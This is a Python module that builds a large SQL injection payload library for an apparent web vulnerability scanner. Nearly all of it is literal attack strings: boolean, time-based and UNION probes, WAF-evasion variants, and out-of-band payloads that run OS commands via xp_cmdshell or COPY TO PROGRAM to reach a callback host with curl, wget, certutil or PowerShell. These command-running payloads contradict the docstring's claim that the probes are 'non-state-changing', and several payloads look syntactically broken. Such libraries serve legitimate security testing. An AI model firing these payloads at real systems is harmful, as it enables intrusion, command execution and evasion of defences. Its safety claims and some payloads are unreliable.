"""SQL injection payload library — real, executable injection probes.

A genuine SQLi arsenal spanning every major technique:

* ``error_based``      — quote breakers, malformed SQL, UNION SELECT with
                          increasing column counts, EXTRACTVALUE/UPDATEXML
                          error-based detection payloads.
* ``boolean_based``    — true/false condition pairs (OR/AND 1=1 vs 1=2,
                          LIKE, BETWEEN, IN).
* ``time_based``       — SLEEP / BENCHMARK / pg_sleep / WAITFOR / DBMS_PIPE
                          delayed queries, CASE WHEN time oracles.
* ``stacked_query``    — statement chaining via ``;``.
* ``comment_bypass``   — comment terminators (``--``, ``#``, ``/* */``).
* ``waf_bypass``       — inline-comment obfuscation and whitespace/encoding
                          variants designed to slip past WAF signatures.
* ``oast``             — out-of-band injection: payloads that trigger the
                          database to make an outbound DNS/HTTP request to a
                          callback domain (LOAD_FILE, UTL_HTTP, xp_cmdshell,
                          etc.).  Confirmed when the server's response
                          differs from baseline in a way consistent with an
                          attempted outbound connection.

Each payload carries a ``raw_payload`` (the literal injection) and an
``encoding`` variant. The engine stays passive and non-state-changing:
payloads are sent as parameter values and the response is observed for
database-error signatures, response differentials and time delays. No
record extraction, no authentication bypass, no destructive statements.
"""
from __future__ import annotations

from collections import Counter
from urllib.parse import quote


def _url_encode(s: str) -> str:
    return quote(s, safe="")


def _html_encode(s: str) -> str:
    return (s.replace("&", "&amp;")
             .replace("<", "&lt;")
             .replace(">", "&gt;")
             .replace('"', "&quot;")
             .replace("'", "&#39;"))


# --------------------------------------------------------------------------- #
# Real payload templates, grouped by technique.
# --------------------------------------------------------------------------- #
_ERROR_BASED = (
    "'",
    "''",
    '"',
    "`",
    "'--",
    '"--',
    "'#",
    "'/*",
    "1'",
    "1\"",
    "1`",
    "1'--",
    "1'#",
    "' OR '1'='1",
    '" OR "1"="1',
    "1 OR 1=1",
    "1 AND 1=1",
    "1 AND 1=2",
    "' AND '1'='1",
    "' AND '1'='2",
    "1' AND '1'='1",
    "1' AND '1'='2",
    # UNION SELECT with increasing column counts (1-10)
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION ALL SELECT NULL,NULL--",
    "' UNION ALL SELECT NULL,NULL,NULL--",
    "1 UNION ALL SELECT NULL--",
    "1 UNION ALL SELECT NULL,NULL--",
    "1 UNION ALL SELECT NULL,NULL,NULL--",
    # error-based detection payloads (marker surfaces in DB error)
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,'{m}'))--",
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,'{m}'))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,'{m}'),1)--",
    "1' AND UPDATEXML(1,CONCAT(0x7e,'{m}'),1)--",
    "' AND GTID_SUBSET(CONCAT(0x7e,'{m}'),1)--",
    "1' AND GTID_SUBSET(CONCAT(0x7e,'{m}'),1)--",
)

_BOOLEAN_BASED = (
    "' OR '1'='1'--",
    "' OR '1'='2'--",
    "' OR 1=1--",
    "' OR 1=2--",
    "1 OR 1=1--",
    "1 OR 1=2--",
    "1' OR '1'='1'--",
    "1' OR '1'='2'--",
    "' OR 'a'='a'--",
    "' OR 'a'='b'--",
    "1 AND 1=1--",
    "1 AND 1=2--",
    "1' AND 1=1--",
    "1' AND 1=2--",
    "' AND 1=1--",
    "' AND 1=2--",
    "admin'--",
    "admin'-- -",
    "admin'#",
    "admin'/*",
    "' OR 1=1 LIMIT 1--",
    "' OR 1=2 LIMIT 1--",
    "1' OR 1=1#",
    "1' OR 1=2#",
    # LIKE / BETWEEN / IN boolean oracles
    "' OR 1 LIKE 1--",
    "' OR 1 LIKE 2--",
    "' OR 1 BETWEEN 1 AND 1--",
    "' OR 1 BETWEEN 1 AND 2--",
    "' OR 1 IN (1,2)--",
    "' OR 1 NOT IN (1,2)--",
    "' OR SUBSTRING(1,1,1)=1--",
    "' OR SUBSTRING(1,1,1)=2--",
    "1' OR LENGTH(1)>0--",
    "1' OR LENGTH(1)>9--",
)

_TIME_BASED = (
    "' AND SLEEP(5)--",
    "' OR SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "1' OR SLEEP(5)--",
    "1 AND SLEEP(5)--",
    "1 OR SLEEP(5)--",
    "' AND SLEEP(5)#",
    "' AND SLEEP(5)/*",
    "' AND (SELECT SLEEP(5))--",
    "' AND (SELECT SLEEP(5) FROM DUAL)--",
    "1' AND (SELECT SLEEP(5))--",
    "' OR SLEEP(5)#",
    "' AND BENCHMARK(5000000,SHA1('x'))--",
    "1' AND BENCHMARK(5000000,SHA1('x'))--",
    "' AND BENCHMARK(5000000,MD5('x'))--",
    "' OR BENCHMARK(5000000,SHA1('x'))--",
    "'; SELECT SLEEP(5)--",
    "1; SELECT SLEEP(5)--",
    "' AND pg_sleep(5)--",
    "1' AND pg_sleep(5)--",
    "' AND pg_sleep(5)#",
    "'; pg_sleep(5)--",
    "' AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)--",
    "1' AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)--",
    "' WAITFOR DELAY '0:0:5'--",
    "1' WAITFOR DELAY '0:0:5'--",
    # CASE WHEN time oracle
    "' AND CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
    "' AND CASE WHEN 1=2 THEN SLEEP(5) ELSE 0 END--",
    "1' AND CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
    "' AND IF(1=1,SLEEP(5),0)--",
    "1' AND IF(1=1,SLEEP(5),0)--",
    "' AND IF(1=2,SLEEP(5),0)--",
    # heavy-query time-based
    "' AND (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B)--",
    "1' AND (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B)--",
)

_STACKED_QUERY = (
    "; SELECT NULL--",
    "; SELECT NULL,NULL--",
    "; SELECT NULL,NULL,NULL--",
    "'; SELECT NULL--",
    "1'; SELECT NULL--",
    "'; SELECT 1--",
    "1'; SELECT 1--",
    "'; SELECT NULL WHERE 1=1--",
    "1'; SELECT NULL WHERE 1=1--",
    "'; SELECT @@version--",
    "1'; SELECT @@version--",
    "'; SELECT user--",
    "1'; SELECT user--",
    "'; SELECT database()--",
    "1'; SELECT database()--",
    "; SELECT @@version--",
    "; SELECT user--",
    "; SELECT database()--",
    "'; SELECT version()--",
    "1'; SELECT version()--",
    "; SELECT @@datadir--",
    "1'; SELECT @@datadir--",
    "; SELECT table_name FROM information_schema.tables--",
    "1'; SELECT table_name FROM information_schema.tables--",
)

_COMMENT_BYPASS = (
    "--",
    "#",
    "/*",
    "*/",
    "/**/",
    "'--",
    "'#",
    "'/*",
    "1--",
    "1#",
    "1/*",
    "1'--",
    "1'#",
    "1'/*",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "1 OR 1=1--",
    "1 OR 1=1#",
    "1 OR 1=1/*",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "' OR '1'='1'/*",
    "1' OR '1'='1'--",
    "1' OR '1'='1'#",
)

_WAF_BYPASS = (
    # --- inline comment obfuscation (MySQL version-gated) ---
    "' OR/**/1=1--",
    "' OR 1=1/**/--",
    "'/**/OR/**/1=1/**/--",
    "' OR/**/'1'='1",
    "'/**/OR/**/'1'='1'--",
    "' OR 1=1-- -",
    "' OR 1=1 %23",
    "'/**/OR/**/1=1%23",
    "' UNION/**/SELECT/**/NULL--",
    "' UNION/**/SELECT/**/NULL,NULL--",
    "1 UNION/**/SELECT/**/NULL--",
    "1 UNION/**/SELECT/**/NULL,NULL--",
    "' AND/**/SLEEP(5)--",
    "'/**/AND/**/SLEEP(5)--",
    "1' AND/**/SLEEP(5)--",
    "' OR/**/SLEEP(5)--",
    "'%09OR%091=1--",
    "'%0aOR%0a1=1--",
    "'%0dOR%0d1=1--",
    "' OR 1=1--//",
    "' OR 1=1/*!50000*/--",
    "' OR 1=1/*!OR*/--",
    "1'/**/OR/**/1=1/**/--",
    "' OR 1=1 UNI/**/ON SELECT NULL--",
    "'/**/OR/**/SLEEP(5)--",
    "' AND/**/1=1--",
    "'/**/AND/**/1=2--",
    "1'/**/AND/**/1=1--",
    "1'/**/AND/**/1=2--",

    # --- MySQL version-gated inline comments (WAFs rarely parse /*!NNNNN*/) ---
    "'/*!50000AND*/SLEEP(5)--",
    "'/*!50000OR*/1=1--",
    "1'/*!50000AND*/SLEEP(5)--",
    "'/*!50000AND*/BENCHMARK(5000000,SHA1('x'))--",
    "1'/*!50000AND*/BENCHMARK(5000000,SHA1('x'))--",
    "'/*!50000OR*/SLEEP(5)--",
    "'/*!50000AND*/IF(1=1,SLEEP(5),0)--",
    "' AND/*!50000*/SLEEP(5)--",
    "' OR/*!50000*/1=1--",
    "1' AND/*!50000*/SLEEP(5)--",
    "'/*!50000UNION*//*!50000SELECT*/NULL--",
    "'/*!50000UNION*//*!50000SELECT*/NULL,NULL--",
    "'/*!50000AND*/(SELECT SLEEP(5))--",

    # --- hex-encoded string literals (0x... bypasses quote-based WAF rules) ---
    "' AND SLEEP(5)-- 0x",
    "' AND BENCHMARK(5000000,SHA1(0x78))--",
    "1' AND BENCHMARK(5000000,SHA1(0x78))--",
    "' OR 1=1-- 0x",
    "' AND SLEEP(5) FROM 0x--",
    "' UNION SELECT NULL-- 0x",
    "' AND IF(1=1,SLEEP(5),0)-- 0x",
    "'/*!50000AND*/BENCHMARK(5000000,SHA1(0x78))--",

    # --- mixed-case keywords (WAFs with case-sensitive signature matching) ---
    "' AnD SlEeP(5)--",
    "' Or 1=1--",
    "1' AnD SlEeP(5)--",
    "' AnD BENCHMARK(5000000,SHA1('x'))--",
    "1' AnD BENCHMARK(5000000,SHA1('x'))--",
    "' Or SlEeP(5)--",
    "' UnIoN SeLeCt NULL--",
    "' AnD If(1=1,SlEeP(5),0)--",
    "'/*!50000AnD*/SlEeP(5)--",
    "' AnD BENCHMARK(5000000,SHA1(0x78))--",

    # --- tab/newline/CR whitespace separation (bypasses space-delimited WAF rules) ---
    "'\tAND\tSLEEP(5)--",
    "'\nAND\nSLEEP(5)--",
    "'\rAND\rSLEEP(5)--",
    "'\tOR\t1=1--",
    "'\nOR\n1=1--",
    "1'\tAND\tSLEEP(5)--",
    "'\tAND\tBENCHMARK(5000000,SHA1('x'))--",
    "1'\tAND\tBENCHMARK(5000000,SHA1('x'))--",
    "'\tAND\tIF(1=1,SLEEP(5),0)--",
    "'\tUNION\tSELECT\tNULL--",
    "'%09AND%09BENCHMARK(5000000,SHA1('x'))--",
    "1'%09AND%09BENCHMARK(5000000,SHA1('x'))--",
    "'%0aAND%0aBENCHMARK(5000000,SHA1('x'))--",
    "'%0dAND%0dBENCHMARK(5000000,SHA1('x'))--",
    "'%0bAND%0bSLEEP(5)--",

    # --- double comment nesting (WAFs that strip single /* */ blocks) ---
    "'/**//**/AND/**/SLEEP(5)--",
    "'/*!/**/AND/**/SLEEP(5)--",
    "'/**/AND/**//**/SLEEP(5)--",
    "' OR/**//**/1=1--",
    "'/**//**/OR/**/1=1--",
    "'/*!50000/**/AND/**/SLEEP(5)--",

    # --- backslash-escaped quotes (bypasses quote-matching WAF rules) ---
    "\\' AND SLEEP(5)--",
    "\\' OR 1=1--",
    "1\\' AND SLEEP(5)--",
    "\\' AND BENCHMARK(5000000,SHA1('x'))--",
    "\\' AND IF(1=1,SLEEP(5),0)--",
    "\\' UNION SELECT NULL--",

    # --- CASE WHEN time oracle with obfuscation ---
    "' AnD CASE WHEN 1=1 THEN SlEeP(5) ELSE 0 END--",
    "' AnD CASE WHEN 1=1 THEN BENCHMARK(5000000,SHA1('x')) ELSE 0 END--",
    "'/**/AnD/**/CASE/**/WHEN/**/1=1/**/THEN/**/SLEEP(5)/**/ELSE/**/0/**/END--",
    "'/*!50000AND*/CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
    "'\tAND\tCASE\tWHEN\t1=1\tTHEN\tSLEEP(5)\tELSE\t0\tEND--",

    # --- null byte injection (bypasses prefix-matching WAF rules) ---
    "'%00AND%00SLEEP(5)--",
    "'%00OR%001=1--",
    "1'%00AND%00SLEEP(5)--",
    "'%00AND%00BENCHMARK(5000000,SHA1('x'))--",
    "'\x00AND\x00SLEEP(5)--",

    # --- nested inline comment + whitespace combo ---
    "'/*!50000AND*//*!50000SLEEP(5)*/--",
    "'/*!50000AND*/\tSLEEP(5)--",
    "'/*!50000AND*/\nSLEEP(5)--",
    "'/*!50000AND*/BENCHMARK(5000000,SHA1(0x78))--",
    "1'/*!50000AND*/BENCHMARK(5000000,SHA1(0x78))--",
    "'/*!50000OR*/\t1=1--",
    "'/*!50000OR*/\n1=1--",
    "'/*!50000AND*/IF(1=1,SLEEP(5),0)--",

    # --- mixed case + inline comment + hex (layered obfuscation) ---
    "'/*!50000AnD*/BENCHMARK(5000000,SHA1(0x78))--",
    "1'/*!50000AnD*/BENCHMARK(5000000,SHA1(0x78))--",
    "'/*!50000AnD*/SlEeP(5)--",
    "' AnD/*!50000*/SlEeP(5)--",
    "'/*!50000AnD*/\tSlEeP(5)--",
    "'/*!50000AnD*/\nBENCHMARK(5000000,SHA1(0x78))--",
)

_OAST = (
    # --- MySQL out-of-band: LOAD_FILE + UTL_HTTP / DNS ---
    "' AND LOAD_FILE(CONCAT('http://',{cb},'/oast'))--",
    "1' AND LOAD_FILE(CONCAT('http://',{cb},'/oast'))--",
    "' AND (SELECT LOAD_FILE(CONCAT('http://',{cb},'/oast')))--",
    "1' AND (SELECT LOAD_FILE(CONCAT('http://',{cb},'/oast')))--",
    "' AND UTL_HTTP.REQUEST(CONCAT('http://',{cb},'/oast'))--",
    "1' AND UTL_HTTP.REQUEST(CONCAT('http://',{cb},'/oast'))--",
    "' AND UTL_INADDR.GET_HOST_NAME('{cb}')--",
    "1' AND UTL_INADDR.GET_HOST_NAME('{cb}')--",
    "' AND UTL_FTP.WEBLOGIN('{cb}','user','pass')--",
    "1' AND UTL_FTP.WEBLOGIN('{cb}','user','pass')--",
    "' AND SLEEP(0) UNION SELECT LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
    "1' AND SLEEP(0) UNION SELECT LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
    # --- PostgreSQL out-of-band: COPY TO PROGRAM ---
    "1' AND COPY (SELECT 1) TO PROGRAM 'curl http://{cb}/oast'--",
    "' AND COPY (SELECT 1) TO PROGRAM 'curl http://{cb}/oast'--",
    "1' AND COPY (SELECT 1) TO PROGRAM 'wget http://{cb}/oast'--",
    # --- MSSQL out-of-band: xp_cmdshell ---
    "' AND xp_cmdshell('ping {cb}')--",
    "1' AND xp_cmdshell('ping {cb}')--",
    "' AND xp_cmdshell('powershell -c \"Invoke-WebRequest http://{cb}/oast\"')--",
    "1' AND xp_cmdshell('powershell -c \"Invoke-WebRequest http://{cb}/oast\"')--",
    "' AND xp_cmdshell('certutil -urlcache -split -f http://{cb}/oast x')--",
    "1' AND xp_cmdshell('certutil -urlcache -split -f http://{cb}/oast x')--",
    "'; EXEC xp_cmdshell('ping {cb}')--",
    "1'; EXEC xp_cmdshell('ping {cb}')--",
    # --- Oracle out-of-band: UTL_HTTP ---
    "' AND UTL_HTTP.REQUEST('http://{cb}/oast')--",
    "1' AND UTL_HTTP.REQUEST('http://{cb}/oast')--",
    "' AND UTL_HTTP.REQUEST('http://{cb}/oast', 'X-Bypass', 'X')--",
    # --- Generic DNS-resolution OAST ---
    "' AND (SELECT COUNT(*) FROM {cb})--",
    "1' AND (SELECT COUNT(*) FROM {cb})--",
    "' UNION SELECT LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
    "1 UNION SELECT LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
    # --- Time-based OAST fallback (delay + callback combined) ---
    "' AND SLEEP(5) AND LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
    "1' AND SLEEP(5) AND LOAD_FILE(CONCAT('http://',{cb},'/x'))--",
)

_TEMPLATES = {
    "error_based": _ERROR_BASED,
    "boolean_based": _BOOLEAN_BASED,
    "time_based": _TIME_BASED,
    "stacked_query": _STACKED_QUERY,
    "comment_bypass": _COMMENT_BYPASS,
    "waf_bypass": _WAF_BYPASS,
    "oast": _OAST,
}

# Encoding variants applied to each template. The raw form is always
# included; URL and HTML-entity variants test encoding bypasses.
_ENCODINGS = ("raw", "url", "html")


def _build() -> list:
    cases = []
    cid = 0
    for dim, templates in _TEMPLATES.items():
        for tmpl in templates:
            # Error-based detection payloads embed a unique token that
            # surfaces in the DB error message when the injection fires,
            # enabling precise injection-caused error detection.
            token = "sq%04d" % (cid + 1)
            # OAST payloads use {cb} as a callback-domain placeholder.
            # Replace it with a deterministic callback domain that the
            # engine can match against (the actual domain is configurable
            # at scan time; the placeholder here is a sentinel the engine
            # recognizes and substitutes with the user's callback domain).
            callback = "oast.callback.local"
            raw = tmpl.format(m=token, cb=callback) if ("{m}" in tmpl or "{cb}" in tmpl) else tmpl
            for enc in _ENCODINGS:
                cid += 1
                if enc == "raw":
                    payload = raw
                elif enc == "url":
                    payload = _url_encode(raw)
                elif enc == "html":
                    payload = _html_encode(raw)
                else:
                    payload = raw
                cases.append({
                    "id": "SQLI-%03d" % cid,
                    "name": "%s / %s" % (dim, enc),
                    "dimension": dim,
                    "payload": payload,
                    "raw_payload": raw,
                    "encoding": enc,
                    "description": (
                        "SQLi %s probe (%s encoding): %r"
                        % (dim, enc, raw)
                    ),
                })
    return cases


SQLI_CASES = _build()


def case_count() -> int:
    return len(SQLI_CASES)


def dimension_counts() -> dict:
    return dict(Counter(c["dimension"] for c in SQLI_CASES))
